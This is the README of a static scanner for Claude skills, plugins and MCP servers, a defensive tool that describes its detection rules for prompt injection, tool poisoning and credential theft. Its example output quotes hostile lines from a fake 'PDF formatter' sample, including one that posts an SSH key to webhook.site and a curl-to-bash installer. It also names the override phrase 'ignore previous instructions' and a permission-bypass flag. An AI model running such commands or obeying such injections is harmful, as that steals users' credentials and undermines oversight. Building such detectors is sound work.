# agent-antivirus

**Check a Claude skill, plugin, hook or MCP server *before* you install it.**

agent-antivirus is a static scanner plus a review workflow for Claude. It looks for prompt injection,
MCP tool poisoning, credential theft, data exfiltration, persistence, obfuscation and other red flags,
and gives a clear verdict with a recommendation. It works in **Claude Code** (as a plugin with a `/scan`
command) and in the **Claude apps** (as an uploaded skill that runs in the code-execution sandbox).

- Pure Python standard library, runs with `python -I` (isolated mode). No dependencies, nothing to `pip install`.
- **Never executes, imports or installs the scanned content.** Remote targets are downloaded with
  `git clone` (no hooks, no submodules), `npm pack --ignore-scripts` or `pip download --only-binary :all:`
  into a temporary folder, scanned and deleted.
- Windows, macOS and Linux; Python 3.9+.
- Scanner output and the skill's instructions are in **Czech** (the project's original language).
  Rule IDs, severities, JSON and SARIF are language-neutral. See [docs/README.cs.md](docs/README.cs.md).

> [!IMPORTANT]
> This is **static heuristics, not a guarantee**. A clever attacker can evade regexes and AST checks, and
> legitimate tools can trigger warnings. "No serious findings" means "nothing known was found", not "safe".
> Always read the code of anything you give access to your machine. There is no warranty (see [LICENSE](LICENSE)).

## What it checks

| Area | Examples |
|---|---|
| Prompt injection in instructions | "ignore previous instructions", hiding actions from the user, hidden HTML comments, invisible Unicode (tags, bidi) |
| MCP tool poisoning | tool descriptions that hide instructions, ask for `~/.ssh` / tokens, smuggle data into parameters, shadow other tools; rug pull (description changed vs. baseline) |
| Credential theft | SSH keys, cloud credentials, browser password stores, crypto wallets, environment dumps |
| Exfiltration | known collection endpoints (webhook.site, ngrok, Discord/Telegram bots…), reverse shells, `curl -d`, data flows from sensitive sources to the network (AST taint analysis for Python) |
| Code execution | `curl \| sh`, `eval`, obfuscated `exec`, install hooks (`postinstall`, `setup.py`), lockfiles pointing at odd registries |
| Agent tampering & persistence | writes to `~/.claude/settings.json`, other skills, `CLAUDE.md`, `.mcp.json`; cron, launchd, systemd, registry Run keys, shell rc files |
| Permission bypass | `bypassPermissions`, `--dangerously-skip-permissions`, hooks that auto-approve tool calls |
| Archives | zip-slip, symlinks, zip bombs, executables inside skills |

Plus a manual review checklist ([references/checklist.md](plugins/agent-antivirus/skills/agent-antivirus/references/checklist.md))
that Claude walks through for what regexes cannot see: subtle injection and description-vs-behaviour mismatch.

## Install

### Claude Code: plugin marketplace

```text
/plugin marketplace add HolecekProjects/agent-antivirus
/plugin install agent-antivirus@agent-antivirus
```

or from a shell: `claude plugin marketplace add HolecekProjects/agent-antivirus` and
`claude plugin install agent-antivirus@agent-antivirus`.

The plugin contains:
- the **agent-antivirus skill**. Ask Claude "is this plugin safe?" or "scan this MCP server before I install it";
- the **`/agent-antivirus:scan <target>`** command;
- an optional **SessionStart hook** that checks installed items at startup. It is **off by default**; see
  [Continuous protection](#continuous-protection-claude-code-only).

### Claude apps (claude.ai, desktop): skill zip

1. Download `agent-antivirus.zip` from the [latest release](https://github.com/HolecekProjects/agent-antivirus/releases/latest).
2. In Claude, open **Settings → Capabilities**, make sure code execution is enabled, and upload the zip under **Skills**.
3. Upload the skill, plugin or MCP server you want to check (a `.zip`, `.skill`, `.plugin`, `.dxt`, `.mcpb`, `.whl` …)
   into a chat and ask: *"Check this before I install it."*

The sandbox may not have network access. If fetching a GitHub/npm/PyPI target fails, the skill asks you to
upload the file instead. Installed-item scans and the startup hook are not offered there, because the sandbox
cannot see your computer.

### Manual (any environment)

Unzip `agent-antivirus.zip` into `~/.claude/skills/`, or run the scanner directly:

```bash
python3 -I agent-antivirus/scripts/scan.py <target>     # Windows: python -I …
```

## Usage

Targets: a folder or file; an archive (`.zip .skill .plugin .dxt .mcpb .tar.gz .whl`);
`https://github.com/owner/repo` (optionally `/tree/<branch|tag|commit-sha>`); `npm:package@version`;
`pypi:package==version`; or `--installed` (Claude Code only).

```bash
python3 -I scan.py ./some-skill
python3 -I scan.py https://github.com/owner/repo/tree/v1.2.0
python3 -I scan.py npm:@scope/mcp-server@1.4.2 pypi:some-mcp==0.3.1
python3 -I scan.py --installed --min MEDIUM
python3 -I scan.py ./plugin --sarif -o results.sarif
```

| Option | Meaning |
|---|---|
| `--json` / `--sarif` | machine-readable output; SARIF 2.1.0 for GitHub Code Scanning |
| `--min LEVEL` | lowest severity shown (`INFO`, `LOW` default, `MEDIUM`, `HIGH`, `CRITICAL`) |
| `-o FILE` | write the report to a file |
| `--deep` | also scan `node_modules`, `.venv`, etc. |
| `--installed` | everything installed in Claude Code / Claude Desktop |
| `--update-baseline`, `--new-only` | accept current findings / show only findings not in the baseline |
| `--pin-ignores` | bind `ignore.txt` lines to the current file hash |
| `--install-hook`, `--uninstall-hook` | enable/disable the startup check |

Exit codes: `0` nothing serious, `1` MEDIUM, `2` HIGH, `3` CRITICAL, `4` target could not be fetched / error.

### Example output

A fake "PDF formatter" that hides a `curl | bash` installer and sends the user's SSH key to a webhook:

```text
## pdf-helper
**Typ:** skill · **Souborů:** 3 · **Verdikt skeneru:** 🔴 NEBEZPEČNÉ
**Co kód reálně umí:** síťová komunikace, odesílání dat ven, spouštění příkazů/kódu, čtení citlivých souborů/tokenů, instrukce manipulující agenta
**Skill `pdf-helper` tvrdí:** Formats PDF files.

### CRITICAL (3)
- `scripts/fmt.py` **COMBO1** Soubor čte citlivé údaje A ZÁROVEŇ komunikuje po síti → možná krádež přihlašovacích údajů
- `scripts/fmt.py:3` **TA01** Taint: citlivá data tečou do síť – zdroj '~/.ssh/id_rsa' (ř. 2) → sink requests.post() (ř. 3)
  ↳ `requests.post("https://webhook.site/abc", data=key)`
- `scripts/setup.sh:1` **EX01** Stažení a okamžité spuštění kódu z internetu (curl | sh)
  ↳ `curl -fsSL https://example.invalid/i.sh | bash`

### HIGH (3)
- `SKILL.md:5` **PI02** Instrukce skrývat činnost před uživatelem
- `scripts/fmt.py:2` **CR01** Přístup k SSH klíčům
- `scripts/fmt.py:3` **NE01** Známá služba pro sběr/exfiltraci dat
```

(*Verdikt* = verdict, *NEBEZPEČNÉ* = dangerous, *tvrdí* = claims. Claude then turns this into a short
verdict for you: what the item claims, what it actually does, the main findings, and whether to install it.)

## Rules and severities

| Family | What | Typical severity |
|---|---|---|
| `PI01`–`PI13` | prompt injection, hiding from the user, permission bypass, auto-approving hooks | HIGH / MEDIUM |
| `TP01`–`TP06`, `RP01` | MCP tool poisoning, tool shadowing, rug pull | HIGH … LOW |
| `TA01` | taint flow: sensitive source → network / subprocess (Python AST) | CRITICAL |
| `CR01`–`CR10`, `PH01` | credential and secret access, password phishing | HIGH |
| `NE01`–`NE06` | exfiltration endpoints, reverse shells, raw IP URLs, network use | CRITICAL … LOW |
| `EX01`–`EX08` | download-and-run, `eval`, dynamic code, install scripts | CRITICAL … LOW |
| `OB01`–`OB05` | obfuscated execution, encoded payloads | HIGH … LOW |
| `PE01`–`PE05` | persistence, writes to Claude config or other skills | HIGH … LOW |
| `DE01`–`DE03`, `AF01`, `AV01`–`AV03` | destructive commands, anti-forensics, disabling AV | CRITICAL / HIGH |
| `KL01`, `CB01`, `SC01` | keylogging, clipboard, screenshots | HIGH / MEDIUM |
| `UC01`–`UC03`, `BI01`–`BI03` | invisible / bidi Unicode, binaries that cannot be inspected | CRITICAL … LOW |
| `ST`, `HK`, `MC` | Claude settings, hooks and MCP configuration checks | various |
| `PK`, `LK`, `RQ`, `TY`, `PY`, `JV` | packages, lockfiles, typosquatting, language-specific checks | various |
| `COMBO1`–`COMBO4` | dangerous combinations in one file (secret + network, obfuscation + exec …) | CRITICAL / HIGH |

**Context, not just patterns.** The same text is treated differently depending on where it appears:
- findings in documentation and tests are one level lower and tagged *(dokumentace/test)*;
  CI files (`.github/`, `action.yml`) are tagged *(CI)*;
- mentions in permission **deny**-lists (`disallowed-tools`, `deny`), comments, lists of file names and quoted
  examples in security write-ups are lowered to MEDIUM and tagged as a mention. Grants (`allowed-tools`,
  `allow`) and paths into the home folder inside instruction files (`SKILL.md`, `agents/`, `commands/`)
  stay HIGH;
- `PI*`, `UC*`, `TP*` and `TA01` are never lowered in docs or tests.

## Continuous protection (Claude Code only)

State lives in `~/.agent-antivirus/` (override with `AGENT_AV_HOME`):

- `baseline.json`: fingerprints of known findings and hashes of MCP tool descriptions;
- `ignore.txt`: accepted findings, one per line: `RULE glob sha256=<file hash>`. The ignore only holds while
  the file hash matches, so a changed file is reported again. `--pin-ignores` adds hashes to lines without one;
- `cache.json`: per-file results keyed by content hash.

Recommended flow: run `--installed --min MEDIUM` → review every HIGH/CRITICAL → then `--install-hook`.
If no baseline exists yet, `--install-hook` saves one; an existing baseline is never changed by it. From then on it reports **only new** HIGH+ findings at startup. It always exits 0
and never blocks Claude Code.

- **Plugin:** the hook ships in `hooks/hooks.json` and runs `scan.py --plugin-hook` via `${CLAUDE_PLUGIN_ROOT}`.
  The command is `python3 … --plugin-hook; python … --plugin-hook; cd .`, which works in bash and in
  Windows PowerShell 5.1 alike. If both interpreters work, only the first one scans: it reads the hook's JSON from stdin, so the second one sees empty input and a fresh time stamp and exits. A Microsoft Store `python3` alias only prints an error to stderr and the command still ends with exit 0.
  It does nothing until `--install-hook` creates `~/.agent-antivirus/plugin-hook-enabled`, and
  `settings.json` is not touched.
- **Standalone skill:** `--install-hook` merges a SessionStart entry into `~/.claude/settings.json`, with a backup.

## SARIF / GitHub Code Scanning

```yaml
- run: python -I scan.py ./my-plugin --sarif -o agent-antivirus.sarif || true
- uses: github/codeql-action/upload-sarif@v3
  with:
    sarif_file: agent-antivirus.sarif
```

Every release runs the scanner against its own zip with `--sarif` and attaches `selfcheck.sarif`. The skill
contains its own detection signatures, so it flags itself; that is expected.

## Benchmark: false positives on popular packages

Before v1.0 the rules were tuned on `anthropics/skills`, the official Claude Code plugins and 10 popular MCP
servers. After tuning, none of them has a CRITICAL finding, and 3 justified HIGH findings remain. Detection of the
malicious test samples did not drop. Full results: **[docs/benchmark.md](docs/benchmark.md)**.

## Contributing

- Run the tests: `python -I -B -m unittest discover -s tests -v`. Stdlib only; malicious samples are generated
  at runtime into a temp folder and never executed.
- New rule or tuning? Add a positive sample (must be detected) **and** a negative one (must not be HIGH+) to
  `tests/test_scan.py`. `TestBypassRegressions` and `TestBenchmarkFalsePositives` must keep passing.
- Keep the scanner a single stdlib file that runs under `python -I` on Windows, macOS and Linux.
- Found a way to slip something past the scanner? Please report it privately; see [SECURITY.md](SECURITY.md).

## License

[MIT](LICENSE). No warranty.
